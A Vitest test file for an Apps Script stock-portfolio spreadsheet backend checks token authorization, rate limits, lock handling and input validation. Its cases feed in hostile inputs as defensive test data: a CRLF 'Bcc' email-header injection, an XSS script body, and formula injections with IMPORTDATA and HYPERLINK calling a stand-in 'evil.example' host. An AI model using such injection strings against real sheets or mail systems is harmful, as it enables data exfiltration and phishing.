import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import vm from "node:vm";
import { describe, expect, it, vi } from "vitest";

interface MockSheet {
  name: string;
  rows: unknown[][];
  formulas: string[][];
  getName: () => string;
  getLastRow: () => number;
  getLastColumn: () => number;
  getDataRange: () => {
    getDisplayValues: () => string[][];
    getFormulas: () => string[][];
  };
  getRange: (r: number, c: number, numR?: number, numC?: number) => {
    getDisplayValues: () => string[][];
    getDisplayValue: () => string;
    getFormulas: () => string[][];
    getFormula: () => string;
    setValues: (vals: unknown[][]) => void;
    setValue: (val: unknown) => void;
    setFormula: (f: string) => void;
    setNumberFormat: (_fmt: string) => void;
    setFontWeight: (_w: string) => void;
    setBackground: (_bg: string) => void;
  };
  insertRowAfter: (afterRow: number) => void;
  hideSheet: () => void;
  setFrozenRows: (_n: number) => void;
}

function createMockSheet(name: string, initialRows: unknown[][], initialFormulas?: string[][]): MockSheet {
  const rows: unknown[][] = initialRows.map((r) => r.slice());
  const formulas: string[][] = (initialFormulas || []).map((r) => r.slice());

  const ensureCell = (r0: number, c0: number) => {
    while (rows.length <= r0) rows.push([]);
    while (formulas.length <= r0) formulas.push([]);
    while (rows[r0].length <= c0) rows[r0].push("");
    while (formulas[r0].length <= c0) formulas[r0].push("");
  };

  return {
    name,
    rows,
    formulas,
    getName: () => name,
    getLastRow: () => rows.length,
    getLastColumn: () => rows.reduce((m, r) => Math.max(m, r.length), 1),
    getDataRange: () => ({
      getDisplayValues: () => rows.map((r) => r.map((v) => (v === null || v === undefined ? "" : String(v)))),
      getFormulas: () => rows.map((r, ri) => r.map((_, ci) => (formulas[ri] && formulas[ri][ci]) || ""))
    }),
    getRange: (r: number, c: number, numR = 1, numC = 1) => {
      if (!Number.isInteger(r) || r < 1 || !Number.isInteger(c) || c < 1) {
        throw new RangeError(`Invalid sheet range coordinates: row=${r}, col=${c}`);
      }
      return {
        getDisplayValues: () => {
        const out: string[][] = [];
        for (let ri = 0; ri < numR; ri++) {
          const line: string[] = [];
          const row = rows[r - 1 + ri] || [];
          for (let ci = 0; ci < numC; ci++) {
            const v = row[c - 1 + ci];
            line.push(v === null || v === undefined ? "" : String(v));
          }
          out.push(line);
        }
        return out;
      },
      getDisplayValue: () => {
        const row = rows[r - 1] || [];
        const v = row[c - 1];
        return v === null || v === undefined ? "" : String(v);
      },
      getFormulas: () => {
        const out: string[][] = [];
        for (let ri = 0; ri < numR; ri++) {
          const line: string[] = [];
          const fRow = formulas[r - 1 + ri] || [];
          for (let ci = 0; ci < numC; ci++) {
            line.push(fRow[c - 1 + ci] || "");
          }
          out.push(line);
        }
        return out;
      },
      getFormula: () => {
        const fRow = formulas[r - 1] || [];
        return fRow[c - 1] || "";
      },
      setValues: (vals: unknown[][]) => {
        for (let ri = 0; ri < vals.length; ri++) {
          for (let ci = 0; ci < vals[ri].length; ci++) {
            ensureCell(r - 1 + ri, c - 1 + ci);
            const v = vals[ri][ci];
            rows[r - 1 + ri][c - 1 + ci] = v;
            if (typeof v === "string" && v.startsWith("=")) {
              formulas[r - 1 + ri][c - 1 + ci] = v;
            }
          }
        }
      },
      setValue: (val: unknown) => {
        ensureCell(r - 1, c - 1);
        rows[r - 1][c - 1] = val;
        if (typeof val === "string" && val.startsWith("=")) {
          formulas[r - 1][c - 1] = val;
        }
      },
      setFormula: (f: string) => {
        ensureCell(r - 1, c - 1);
        rows[r - 1][c - 1] = f;
        formulas[r - 1][c - 1] = f;
      },
      setNumberFormat: () => {},
      setFontWeight: () => {},
      setBackground: () => {}
      };
    },
    insertRowAfter: (afterRow: number) => {
      rows.splice(afterRow, 0, []);
      formulas.splice(afterRow, 0, []);
    },
    hideSheet: () => {},
    setFrozenRows: () => {}
  };
}

function loadGasSandbox(customSheets?: Record<string, MockSheet>) {
  const codePath = path.resolve(import.meta.dirname, "../apps-script/Code.gs");
  const code = fs.readFileSync(codePath, "utf8");

  const defaultSheets: Record<string, MockSheet> = customSheets || {
    整體財務狀況: createMockSheet(
      "整體財務狀況",
      [
        ["資產項目", "持有股數", "目前股價", "台幣現值", "佔比", "備註", "Initial Shares", "Initial Cost"],
        ["台幣活存", "", "", "100000", "25%", "", "", ""],
        ["美金活存", "", "", "32500", "8%", "", "", ""],
        ["0050", "1000", "50", "50000", "12%", "", "500", "45"],
        ["VT", "10", "100", "32500", "8%", "", "", ""],
        ["現金部位資產", "", "", "132500", "", "", "", ""],
        ["台股部位資產", "", "", "50000", "", "", "", ""],
        ["美股部位資產", "", "", "32500", "", "", "", ""],
        ["當前總資產", "", "", "215000", "100%", "", "", ""],
        ["資產槓桿比", "0.38", "", "", "", "", "", ""]
      ],
      [
        ["", "", "", "", "", "", "", ""],
        ["", "", "", "", "", "", "", ""],
        ["", "", "", '=1000 * GOOGLEFINANCE("CURRENCY:USDTWD")', "", "", "", ""],
        ["", '=SUMIFS(\'台股交易明細\'!$G:$G,\'台股交易明細\'!$D:$D,"TPE:0050")', '=GOOGLEFINANCE("TPE:0050", "price")', "=FLOOR(B4*C4)", "", "", "", ""],
        ["", '=SUMIFS(\'美股交易明細\'!$G:$G,\'美股交易明細\'!$D:$D,"VT")', '=GOOGLEFINANCE("VT", "price")', '=ROUND(B5*C5*GOOGLEFINANCE("CURRENCY:USDTWD"))', "", "", "", ""],
        ["", "", "", "=SUM(D2:D3)", "", "", "", ""],
        ["", "", "", "=SUM(D4:D4)", "", "", "", ""],
        ["", "", "", "=SUM(D5:D5)", "", "", "", ""],
        ["", "", "", "=SUM(D2:D5)", "=SUM(E2:E5)", "", "", ""],
        ["", "=(D7 + D8) / D9", "", "", "", "", "", ""]
      ]
    ),
    台股交易明細: createMockSheet("台股交易明細", [
      ["日期", "買賣別", "交易性質", "股票代碼", "金額", "成交股價", "股數", "手續費", "備註"],
      ["2026/01/15", "買進", "一次買入", "TPE:0050", "50000", "50", "1000", "1", ""],
      ["2026/02/27", "買入", "定期定額", "TPE:0050", "25000", "", "", "1", "pending"]
    ]),
    美股交易明細: createMockSheet("美股交易明細", [
      ["日期", "買賣別", "交易性質", "股票代碼", "金額(USD)", "成交股價(USD)", "股數", "備註", "參考匯率"],
      ["2026/01/20", "BUY", "一次買入", "VT", "1000", "100", "10", "", "32.5"]
    ]),
    歷史紀錄: createMockSheet("歷史紀錄", [
      ["日期", "台股部位", "美股部位", "總資產"],
      ["2026/02/15", "60000", "40000", "230000"],
      ["2026/01/15", "50000", "32500", "215000"]
    ]),
    _大盤基準快取: createMockSheet("_大盤基準快取", [
      ["TPE:0050", "Close", "VT", "Close", "VOO", "Close", "QQQ", "Close", "USDTWD", "Close"]
    ])
  };

  const scriptProps = new Map<string, string>();
  const userProps = new Map<string, string>();
  const scriptCache = new Map<string, string>();
  const sentEmails: Array<{ to: string; subject: string; htmlBody: string; lockHeldDuringSend: boolean }> = [];
  const shownModals: Array<{ html: string; title: string }> = [];
  const lockCalls = { waitLock: 0, releaseLock: 0 };

  const makeProps = (m: Map<string, string>) => ({
    getProperty: (k: string) => (m.has(k) ? m.get(k)! : null),
    setProperty: (k: string, v: string) => {
      m.set(k, String(v));
    },
    deleteProperty: (k: string) => {
      m.delete(k);
    }
  });

  const ss = {
    getId: () => "mock-sheet-id-1",
    getName: () => "Mock Portfolio",
    getUrl: () => "https://docs.google.com/spreadsheets/d/mock-sheet-id-1/edit",
    getSheetByName: (n: string) => defaultSheets[n] || null,
    getSheets: () => Object.values(defaultSheets),
    insertSheet: (n: string) => {
      const sh = createMockSheet(n, []);
      defaultSheets[n] = sh;
      return sh;
    }
  };

  const htmlServiceCreateFromFile = vi.fn((_name: string) => ({
    getContent: () =>
      '<!DOCTYPE html><html><head><title>App</title><script type="module">window.__BOOT__=1;</script></head><body>OK</body></html>',
    setTitle: function () { return this; },
    addMetaTag: function () { return this; },
    setXFrameOptionsMode: function () { return this; },
    setWidth: function () { return this; },
    setHeight: function () { return this; }
  }));

  const htmlServiceCreate = vi.fn((html: string) => ({
    _html: html,
    getContent: () => html,
    setWidth: function () { return this; },
    setHeight: function () { return this; }
  }));

  const contextObj: Record<string, unknown> = {
    console,
    Date,
    Math,
    JSON,
    Number,
    String,
    Boolean,
    Array,
    Object,
    RegExp,
    Error,
    isFinite,
    isNaN,
    parseFloat,
    parseInt,
    Logger: { log: vi.fn() },
    SpreadsheetApp: {
      getActiveSpreadsheet: () => ss,
      openById: () => ss,
      flush: vi.fn(),
      getUi: () => ({
        showModalDialog: (out: { getContent: () => string }, title: string) => {
          shownModals.push({ html: out.getContent(), title });
        },
        alert: vi.fn(),
        ButtonSet: { OK: "OK" }
      })
    },
    Session: {
      getActiveUser: () => ({ getEmail: () => "owner@example.com" }),
      getEffectiveUser: () => ({ getEmail: () => "owner@example.com" }),
      getScriptTimeZone: () => "Asia/Taipei"
    },
    PropertiesService: {
      getScriptProperties: () => makeProps(scriptProps),
      getUserProperties: () => makeProps(userProps)
    },
    CacheService: {
      getScriptCache: () => ({
        get: (k: string) => (scriptCache.has(k) ? scriptCache.get(k)! : null),
        put: (k: string, v: string, _ttl: number) => {
          scriptCache.set(k, String(v));
        },
        remove: (k: string) => {
          scriptCache.delete(k);
        }
      })
    },
    LockService: {
      getScriptLock: () => ({
        waitLock: (_ms: number) => {
          lockCalls.waitLock += 1;
        },
        releaseLock: () => {
          lockCalls.releaseLock += 1;
        }
      })
    },
    Utilities: {
      getUuid: () => crypto.randomUUID(),
      formatDate: (d: Date, _tz: string, fmt: string) => {
        const yyyy = d.getUTCFullYear();
        const MM = String(d.getUTCMonth() + 1).padStart(2, "0");
        const dd = String(d.getUTCDate()).padStart(2, "0");
        const HH = String(d.getUTCHours()).padStart(2, "0");
        const mm = String(d.getUTCMinutes()).padStart(2, "0");
        const ssVal = String(d.getUTCSeconds()).padStart(2, "0");
        return fmt
          .replace("yyyy", String(yyyy))
          .replace("MM", MM)
          .replace("dd", dd)
          .replace("HH", HH)
          .replace("mm", mm)
          .replace("ss", ssVal)
          .replace("M", String(d.getUTCMonth() + 1))
          .replace("d", String(d.getUTCDate()));
      }
    },
    ContentService: {
      MimeType: { JSON: "application/json" },
      createTextOutput: (txt: string) => ({
        _content: txt,
        _mimeType: "text/plain",
        setMimeType(m: string) {
          this._mimeType = m;
          return this;
        },
        getContent() {
          return this._content;
        },
        getMimeType() {
          return this._mimeType;
        }
      })
    },
    HtmlService: {
      XFrameOptionsMode: { ALLOWALL: "ALLOWALL" },
      createHtmlOutputFromFile: htmlServiceCreateFromFile,
      createHtmlOutput: htmlServiceCreate
    },
    MailApp: {
      sendEmail: (opts: { to: string; subject: string; htmlBody: string }) => {
        sentEmails.push({
          ...opts,
          lockHeldDuringSend: lockCalls.waitLock > lockCalls.releaseLock
        });
      }
    },
    ScriptApp: {
      getService: () => ({ getUrl: () => "https://script.google.com/macros/s/mock/exec" }),
      getProjectTriggers: () => [],
      deleteTrigger: vi.fn(),
      newTrigger: () => ({
        timeBased: () => ({
          onMonthDay: () => ({ atHour: () => ({ create: vi.fn() }) }),
          everyDays: () => ({ atHour: () => ({ create: vi.fn() }) })
        })
      })
    }
  };

  const ctx = vm.createContext(contextObj);
  vm.runInContext(code, ctx, { filename: "Code.gs" });

  return {
    ctx: ctx as Record<string, (...args: unknown[]) => unknown>,
    sheets: defaultSheets,
    scriptProps,
    userProps,
    scriptCache,
    sentEmails,
    shownModals,
    lockCalls,
    htmlServiceCreateFromFile
  };
}

describe("Apps Script Code.gs P0 security & validation", () => {
  it("returns pure ContentService JSON from doGet() without serving HtmlService or ALLOWALL", () => {
    const { ctx, htmlServiceCreateFromFile } = loadGasSandbox();
    const out = ctx.doGet() as { getContent: () => string; getMimeType: () => string };
    expect(htmlServiceCreateFromFile).not.toHaveBeenCalled();
    expect(out.getMimeType()).toBe("application/json");
    const parsed = JSON.parse(out.getContent());
    expect(parsed.ok).toBe(false);
    expect(parsed.error).toBe("API_ONLY");
  });

  it("rejects empty or invalid clientToken even when getActiveSpreadsheet() and owner email match", () => {
    const { ctx } = loadGasSandbox();
    expect(() => ctx.getPortfolioPayload("")).toThrow(/UNAUTHORIZED_PWA_TOKEN/);
    expect(() => ctx.getPortfolioPayload("forged-token")).toThrow(/UNAUTHORIZED_PWA_TOKEN/);
    expect(() => ctx.resetPwaTokenFromSheetMenu("")).toThrow(/UNAUTHORIZED_MODAL_SESSION/);
    expect(() => ctx.saveExecUrlFromMenu("https://script.google.com/macros/s/abc/exec", "")).toThrow(
      /UNAUTHORIZED_MODAL_SESSION/
    );
    expect(() => ctx.clearSavedExecUrlFromMenu("")).toThrow(/UNAUTHORIZED_MODAL_SESSION/);
  });

  it("authorizes valid server-issued modal nonces and valid PWA_API_TOKEN", () => {
    const { ctx, shownModals, scriptProps } = loadGasSandbox();
    ctx.openDashboardModal();
    expect(shownModals).toHaveLength(1);
    const modalHtml = shownModals[0].html;
    const match = modalHtml.match(/window\.__GAS_MODAL_NONCE__="([^"]+)"/);
    expect(match).not.toBeNull();
    const modalNonce = match![1];
    expect(modalNonce.startsWith("MN1_")).toBe(true);

    // Nonce script MUST be injected immediately after <head> and BEFORE any <script type="module">
    const headIdx = modalHtml.indexOf("<head>");
    const nonceIdx = modalHtml.indexOf("<script>window.__GAS_MODAL_NONCE__=");
    const moduleScriptIdx = modalHtml.indexOf('<script type="module">');
    expect(headIdx).toBeGreaterThanOrEqual(0);
    expect(nonceIdx).toBe(headIdx + "<head>".length);
    expect(moduleScriptIdx).toBeGreaterThan(nonceIdx);

    const payload = ctx.getPortfolioPayload(modalNonce) as { schemaVersion: number };
    expect(payload.schemaVersion).toBe(2);

    // Pairing dialog nonce allows rotating token & saving exec URL
    ctx.openPwaPairingDialog();
    const pairMatch = shownModals[1].html.match(/var modalNonce="([^"]+)"/);
    expect(pairMatch).not.toBeNull();
    const pairNonce = pairMatch![1];
    const rotated = ctx.resetPwaTokenFromSheetMenu(pairNonce) as { ok: boolean; token: string };
    expect(rotated.ok).toBe(true);
    expect(rotated.token).toBe(scriptProps.get("PWA_API_TOKEN"));

    // Valid PWA_API_TOKEN also authorizes getPortfolioPayload
    const viaApiToken = ctx.getPortfolioPayload(rotated.token) as { schemaVersion: number };
    expect(viaApiToken.schemaVersion).toBe(2);
  });

  it("locks down sendMonthlyReportNow against htmlBody/subject injection, CRLF email injection, and abuse", () => {
    const { ctx, scriptProps, sentEmails, lockCalls } = loadGasSandbox();
    const token = "a".repeat(64);
    scriptProps.set("PWA_API_TOKEN", token);

    expect(() =>
      ctx.sendMonthlyReportNow({ email: "victim@example.com\r\nBcc: evil@attacker.com" }, token)
    ).toThrow(/換行/);

    expect(() => ctx.sendMonthlyReportNow({ email: "not-an-email" }, token)).toThrow(/Email/);

    for (let i = 0; i < 5; i++) {
      ctx.sendMonthlyReportNow(
        {
          email: "owner@example.com",
          yearMonth: "2026-01",
          subject: "PHISHING SUBJECT",
          htmlBody: "<script>alert('xss')</script>FREE MONEY"
        },
        token
      );
    }
    expect(sentEmails).toHaveLength(5);
    expect(sentEmails[0].subject).not.toContain("PHISHING");
    expect(sentEmails[0].htmlBody).not.toContain("FREE MONEY");
    expect(sentEmails[0].htmlBody).toContain("2026-01");
    // Rate-limit check acquires ScriptLock atomically and releases BEFORE MailApp.sendEmail runs
    expect(lockCalls.waitLock).toBe(5);
    expect(lockCalls.releaseLock).toBe(5);
    for (const email of sentEmails) {
      expect(email.lockHeldDuringSend).toBe(false);
    }

    // 6th email in same hour must be rate-limited and still release ScriptLock
    expect(() =>
      ctx.sendMonthlyReportNow({ email: "owner@example.com", yearMonth: "2026-01" }, token)
    ).toThrow(/上限/);
    expect(lockCalls.waitLock).toBe(6);
    expect(lockCalls.releaseLock).toBe(6);
  });

  it("survives corrupted JSON in ScriptProperties when calling getPortfolioPayload", () => {
    const { ctx, scriptProps } = loadGasSandbox();
    const token = "b".repeat(64);
    scriptProps.set("PWA_API_TOKEN", token);
    scriptProps.set("wealth_custom_costs_v1", "{corrupt-json!!!");
    scriptProps.set("wealth_rebalance_targets_v1", "not json");

    const res = ctx.getPortfolioPayload(token) as { customCosts: unknown; rebalanceTargets: unknown };
    expect(res.customCosts).toBeNull();
    expect(res.rebalanceTargets).toBeNull();
  });

  it("blocks ticker formula injection, escapes sheet text formulas, rejects NaN, and preserves custom headers", () => {
    const { ctx, scriptProps, sheets } = loadGasSandbox();
    const token = "c".repeat(64);
    scriptProps.set("PWA_API_TOKEN", token);

    // Malicious ticker containing quote/formula must be rejected
    expect(() =>
      ctx.submitTrade(
        {
          market: "TW",
          side: "買入",
          tradeType: "一次買入",
          date: "2026-03-01",
          ticker: '0050","price")+IMPORTDATA("https://evil.example")',
          price: "50",
          shares: "100"
        },
        token
      )
    ).toThrow(/股票代碼格式不正確/);

    // Formula-prefixed note, tradeType, displayName must be neutralized with leading single quote
    ctx.submitTrade(
      {
        market: "TW",
        side: "買入",
        tradeType: "=HYPERLINK(\"https://evil\")",
        date: "2026-03-01",
        ticker: "TPE:2330",
        price: "1000",
        shares: "10",
        note: '  =IMPORTDATA("https://evil.example")',
        displayName: "+TSMC",
        addToOverview: true
      },
      token
    );
    const twRows = sheets["台股交易明細"].rows;
    const lastTw = twRows[twRows.length - 1];
    expect(lastTw[2]).toBe('\'=HYPERLINK("https://evil")');
    expect(lastTw[8]).toBe('\'=IMPORTDATA("https://evil.example")');
    const ovRows = sheets["整體財務狀況"].rows;
    const tsmcRow = ovRows.find((r) => r[0] === "'+TSMC");
    expect(tsmcRow).toBeDefined();

    // NaN / invalid numbers rejected in updateCashBalance & fillPendingDca & updateInitialCost
    expect(() => ctx.updateCashBalance({ accountName: "台幣活存", amount: "NaN" }, token)).toThrow();
    expect(() => ctx.updateCashBalance({ accountName: "台幣活存", amount: "" }, token)).toThrow();
    expect(() => ctx.updateCashBalance({ accountName: "台幣活存", amount: -10 }, token)).toThrow();
    expect(() => ctx.fillPendingDca({ rowNumber: "NaN", price: 50 }, token)).toThrow();
    expect(() => ctx.fillPendingDca({ rowNumber: 3.5, price: 50 }, token)).toThrow();
    expect(() => ctx.fillPendingDca({ rowNumber: 3, price: "NaN" }, token)).toThrow();
    expect(() =>
      ctx.updateInitialCost({ holdingName: "0050", initQty: "NaN", initAvgCost: 50 }, token)
    ).toThrow();

    // updateInitialCost preserves custom English headers ("Initial Shares", "Initial Cost")
    ctx.updateInitialCost({ holdingName: "0050", initQty: 600, initAvgCost: 48.5 }, token);
    expect(sheets["整體財務狀況"].rows[0][6]).toBe("Initial Shares");
    expect(sheets["整體財務狀況"].rows[0][7]).toBe("Initial Cost");
  });

  it("acquires and always releases LockService script lock across all mutating endpoints", () => {
    const { ctx, scriptProps, lockCalls } = loadGasSandbox();
    const token = "d".repeat(64);
    scriptProps.set("PWA_API_TOKEN", token);

    ctx.submitTrade(
      {
        market: "TW",
        side: "買入",
        tradeType: "一次買入",
        date: "2026-03-02",
        ticker: "TPE:0050",
        price: "55",
        shares: "100"
      },
      token
    );
    ctx.fillPendingDca({ rowNumber: 3, price: 54 }, token);
    ctx.updateCashBalance({ accountName: "台幣活存", amount: 120000 }, token);
    ctx.updateInitialCost({ holdingName: "0050", initQty: 500, initAvgCost: 46 }, token);
    ctx.recordDailyHistorySnapshot();

    expect(lockCalls.waitLock).toBe(5);
    expect(lockCalls.releaseLock).toBe(5);

    // Lock must still be released when an inner write throws
    expect(() => ctx.updateCashBalance({ accountName: "不存在的帳戶", amount: 100 }, token)).toThrow();
    expect(lockCalls.waitLock).toBe(6);
    expect(lockCalls.releaseLock).toBe(6);
  });

  it("sorts reversed history and normalizes 買進/BUY sides in buildStandaloneMonthlyReport_", () => {
    const { ctx, scriptProps, sentEmails } = loadGasSandbox();
    const token = "e".repeat(64);
    scriptProps.set("PWA_API_TOKEN", token);

    // Default mock sheet has 歷史紀錄 reversed (2026/02/15 before 2026/01/15),
    // TW trade with side "買進" (50,000), and US trade with side "BUY" ($1,000) in 2026-01
    ctx.sendMonthlyReportNow({ email: "owner@example.com", yearMonth: "2026-01" }, token);
    ctx.sendMonthlyReportNow({ email: "owner@example.com", yearMonth: "2026-02" }, token);

    const janHtml = sentEmails[0].htmlBody;
    // "買進" and "BUY" must be counted as buys, NOT sells
    expect(janHtml).toContain("台股買入 NT$50,000 ／ 賣出 NT$0");
    expect(janHtml).toContain("美股買入 USD $1000.00 ／ 賣出 USD $0.00");

    const febHtml = sentEmails[1].htmlBody;
    // Reversed history must still recognize Jan (215,000) as prevEndVal for Feb (230,000) -> +NT$15,000
    expect(febHtml).toContain("+NT$15,000");
    expect(febHtml).toContain("NT$230,000");
  });

  it("throws clean header-missing errors instead of calling getRange(row, 0) when Pass 3 returns -1", () => {
    // Construct colliding headers where fallback slots are occupied by other fields so Pass 3 yields -1:
    // - Overview col 0 = "目前股價" (occupies fallback 0 of "name"), col 3 = "備註" (occupies fallback 3 of "valueTwd")
    // - TW trades col 0 = "股票代碼" (occupies fallback 0 of "date"), col 5 = "備註" (occupies fallback 5 of "price")
    const badSheets: Record<string, MockSheet> = {
      整體財務狀況: createMockSheet("整體財務狀況", [
        ["目前股價", "持有股數", "佔比", "備註"],
        ["50", "100", "10%", ""]
      ]),
      台股交易明細: createMockSheet("台股交易明細", [
        ["股票代碼", "買賣別", "交易性質", "金額", "股數", "備註"],
        ["TPE:0050", "買入", "定期定額", "25000", "", ""]
      ]),
      美股交易明細: createMockSheet("美股交易明細", [
        ["股票代碼", "買賣別", "交易性質", "金額(USD)", "股數", "備註"],
        ["VT", "買入", "一次買入", "1000", "10", ""]
      ]),
      歷史紀錄: createMockSheet("歷史紀錄", [["日期", "台股部位", "美股部位", "總資產"]]),
      _大盤基準快取: createMockSheet("_大盤基準快取", [["TPE:0050", "Close"]])
    };
    const { ctx, scriptProps, lockCalls } = loadGasSandbox(badSheets);
    const token = "f".repeat(64);
    scriptProps.set("PWA_API_TOKEN", token);

    expect(() => ctx.fillPendingDca({ rowNumber: 2, price: 55 }, token)).toThrow(/欄位表頭不完整.*成交股價/);
    expect(() => ctx.updateCashBalance({ accountName: "台幣活存", amount: 5000 }, token)).toThrow(
      /欄位表頭不完整.*資產項目/
    );
    expect(() => ctx.updateInitialCost({ holdingName: "0050", initQty: 100, initAvgCost: 50 }, token)).toThrow(
      /欄位表頭不完整.*資產項目/
    );
    expect(() =>
      ctx.submitTrade(
        {
          market: "TW",
          side: "買入",
          tradeType: "一次買入",
          date: "2026-03-01",
          ticker: "TPE:0050",
          price: "50",
          shares: "100"
        },
        token
      )
    ).toThrow(/欄位表頭不完整/);
    expect(() =>
      ctx.submitTrade(
        {
          market: "US",
          side: "買入",
          tradeType: "一次買入",
          date: "2026-03-01",
          ticker: "VT",
          price: "100",
          shares: "10"
        },
        token
      )
    ).toThrow(/欄位表頭不完整/);

    // Every rejected write must still release LockService cleanly
    expect(lockCalls.waitLock).toBe(5);
    expect(lockCalls.releaseLock).toBe(5);
  });
});
